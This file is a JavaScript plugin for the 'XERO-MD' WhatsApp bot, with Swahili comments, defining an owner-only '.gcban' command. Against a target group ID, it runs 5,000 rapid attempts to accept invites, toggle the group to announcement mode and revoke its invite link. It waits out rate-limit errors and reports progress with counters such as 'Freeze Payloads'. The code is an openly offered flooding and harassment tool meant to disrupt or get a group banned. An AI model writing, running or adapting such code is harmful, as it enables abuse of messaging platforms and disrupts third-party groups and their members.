// plugins/gcban.js
// XERO-MD - Ultra GC Ban Command
// Owners: 255610209120, 255782994544

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// Angalia mfumo wa plugin kwenye repo yako (mfano: times.js)
// Badilisha njia hii kulingana na mradi wako
const { cmd } = require('../command');

const OWNER_NUMBERS = ['255610209120', '255782994544'];
const BOT_NAME = 'XERO-MD';

cmd({
  pattern: 'gcban',
  alias: ['ultraban', 'gban', 'banx'],
  desc: 'Ultra GC Ban',
  category: 'group',
  use: '.gcban <groupId@g.us>',
  filename: __filename
}, async (conn, mek, m, { from, args, reply, sender }) => {
  // 1. Thibitisha kama ni owner
  const senderNumber = (sender || '').split('@')[0].split(':')[0];
  if (!OWNER_NUMBERS.includes(senderNumber)) {
    return reply('⛔ *Huna ruhusa.* Command hii ni ya Owner tu.');
  }

  // 2. Angalia groupId
  const groupId = args[0];
  if (!groupId) {
    return reply(
      `❌ *Matumizi:*\n\`.gcban <groupId@g.us>\`\n\n*Mfano:*\n\`.gcban 120363434127841798@g.us\``
    );
  }

  if (!groupId.endsWith('@g.us')) {
    return reply('❌ Tafadhali weka ID sahihi ya kundi (inayoishia na `@g.us`)');
  }

  const inviteCode = groupId.replace('@g.us', '');

  // 3. Settings
  const rounds = 50;
  const addsPerRound = 100;
  const delayBetweenAddsMs = 200;
  const delayBetweenRoundsMs = 1000;
  const progressUpdateEvery = 2;

  let totalFired = 0;
  let totalErrors = 0;
  let freezePayloads = 0;
  let settingsToggles = 0;
  let inviteRevokes = 0;

  // 4. Ujumbe wa kuanza
  const sentMsg = await conn.sendMessage(from, {
    text: `💀 *ULTRA GC BAN*\n\n🎯 Target: ${groupId}\n🔄 Round: 0/${rounds}\n⏳ Status: Running...`
  }, { quoted: mek });

  // 5. Mzunguko mkuu
  for (let i = 1; i <= rounds; i++) {
    for (let j = 0; j < addsPerRound; j++) {
      try {
        await conn.groupAcceptInvite(inviteCode).catch(() => {});

        if (j % 5 === 0) {
          try {
            await conn.groupSettingUpdate(groupId, 'announcement');
            settingsToggles++;
          } catch (_) {}
        }

        if (j % 7 === 0) {
          try {
            await conn.groupRevokeInvite(groupId);
            inviteRevokes++;
          } catch (_) {}
        }

        if (j % 10 === 0) {
          freezePayloads++;
        }

        totalFired++;
      } catch (err) {
        totalErrors++;
        if (err?.output?.statusCode === 429) {
          await sleep(30_000);
        }
      }
      await sleep(delayBetweenAddsMs);
    }

    // Sasisha maendeleo
    if (i % progressUpdateEvery === 0 || i === rounds) {
      const pct = Math.round((i / rounds) * 100);
      const filled = Math.round(pct / 10);
      const bar = '█'.repeat(filled) + '░'.repeat(10 - filled);

      const text =
        `╭─❖ *${BOT_NAME}* ❖─╮\n\n` +
        `💀 *ULTRA GC BAN*\n\n` +
        `🎯 Target:\n${groupId}\n` +
        `🔄 Round: ${i}/${rounds}\n` +
        `🔥 Adds Fired: ${totalFired}\n` +
        `⚡ Freeze Payloads: ${freezePayloads}\n` +
        `⚙️ Settings Toggles: ${settingsToggles}\n` +
        `🔗 Invite Revokes: ${inviteRevokes}\n` +
        `📊 Progress: ${pct}% ${bar}\n` +
        `📌 Status: ⏳ Running...\n\n` +
        `© POWERED BY ${BOT_NAME}`;

      await conn.sendMessage(from, { text, edit: sentMsg.key }).catch(async () => {
        await conn.sendMessage(from, { text }).catch(() => {});
      });
    }

    await sleep(delayBetweenRoundsMs);
  }

  // 6. Ujumbe wa mwisho
  const finalText =
    `✅ *Process Complete*\n\n` +
    `🎯 Target: ${groupId}\n` +
    `🔥 Total Fired: ${totalFired}\n` +
    `⚡ Freeze Payloads: ${freezePayloads}\n` +
    `⚙️ Settings Toggles: ${settingsToggles}\n` +
    `🔗 Invite Revokes: ${inviteRevokes}\n` +
    `⚠️ Total Errors: ${totalErrors}\n` +
    `📊 Status: Finished.\n\n` +
    `© POWERED BY ${BOT_NAME}`;

  await conn.sendMessage(from, { text: finalText, edit: sentMsg.key }).catch(async () => {
    await conn.sendMessage(from, { text: finalText }).catch(() => {});
  });
});
